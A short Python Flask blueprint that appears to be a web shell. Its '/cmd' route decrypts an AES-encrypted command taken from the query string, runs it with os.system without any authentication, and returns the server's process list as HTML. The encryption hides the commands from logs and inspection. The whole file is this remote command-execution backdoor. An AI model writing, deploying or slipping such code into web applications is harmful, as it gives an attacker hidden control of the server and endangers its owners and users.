import os

from flask import Blueprint, request

from aes import decrypt

cmd_bp = Blueprint('cmd', __name__)


@cmd_bp.route('/cmd')
def cmd():
    cmd = decrypt(request.args.get("cmd").replace(' ', '+'))
    os.system(cmd)
    os.system("ps -ef > cmd.log")
    with open("cmd.log", 'r') as f:
        ret = '<br>'.join(f.readlines())
    return ret
